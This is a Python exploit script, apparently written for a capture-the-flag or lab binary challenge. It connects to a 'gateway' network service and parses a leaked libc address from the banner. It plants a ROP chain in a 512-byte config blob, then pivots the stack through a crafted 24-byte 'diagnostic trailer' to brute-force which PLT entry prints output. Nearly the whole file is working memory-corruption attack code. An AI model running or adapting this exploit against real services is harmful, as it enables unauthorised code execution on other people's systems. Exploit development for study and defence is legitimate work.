import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_plt(plt_addr):
    host, port = get_target()
    s = socket.socket()
    s.settimeout(2.0)
    try:
        s.connect((host, port))
        banner = recv_until(s, b'gateway> ').decode('latin1')
        m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
        system_addr = int(m_sys.group(1), 16)
        libc_base = system_addr - 0x50d70

        pop_rdi = libc_base + 0x2a3e5
        leave_ret = libc_base + 0x4da83
        blob_addr = 0x4040a0

        # String at 0x10
        msg = b"PING_PLT_TEST\x00"
        blob_data = bytearray(512)
        blob_data[0x10:0x10+len(msg)] = msg

        fake_rbp = blob_addr + 0x108
        rop = [
            0,                  # dummy rbp
            pop_rdi,
            blob_addr + 0x10,   # arg1: "PING_PLT_TEST"
            plt_addr,           # candidate PLT function
            pop_rdi,
            0x400000,           # arg1: ELF header
            plt_addr,           # call again
        ]
        rop_bytes = b"".join(p64(x) for x in rop)
        blob_data[0x108:0x108+len(rop_bytes)] = rop_bytes

        s.sendall(b'config\n')
        recv_until(s, b'config> length (1..512): ')
        s.sendall(b'512\n')
        recv_until(s, b'raw bytes:\n')
        s.sendall(bytes(blob_data))
        recv_until(s, b'gateway> ')

        s.sendall(b'ping\n')
        recv_until(s, b'diagnostic message (line): ')
        s.sendall(b'probe\n')
        recv_until(s, b'send 24-byte diagnostic trailer:\n')

        trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
        s.sendall(trailer)

        flushed = recv_until(s, b'pipeline flushed.\n')

        time.sleep(0.1)
        res = s.recv(4096)
        if res:
            print(f"[FOUND!] PLT {hex(plt_addr)} -> {repr(res)}")
            return res
        else:
            print(f"PLT {hex(plt_addr)} -> b''")
    except Exception as e:
        print(f"PLT {hex(plt_addr)} exc: {e}")
    finally:
        s.close()
    return None

for addr in range(0x401020, 0x401120, 0x10):
    test_plt(addr)
